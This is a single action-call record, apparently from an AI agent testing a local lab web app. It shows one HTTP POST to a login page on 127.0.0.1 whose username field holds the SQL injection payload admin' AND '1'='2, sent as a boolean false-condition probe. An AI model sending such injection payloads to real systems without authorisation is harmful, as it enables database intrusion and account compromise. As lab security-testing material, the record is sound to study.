# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; expect {\"response\":\"username\"} confirming FALSE oracle when AND condition is unsatisfiable","directly_call_identifier":"sqli_false_confirm_and_1eq2","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' AND '1'='2\u0026password=x\u0026submit=submit","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32812/index.php"}}
```

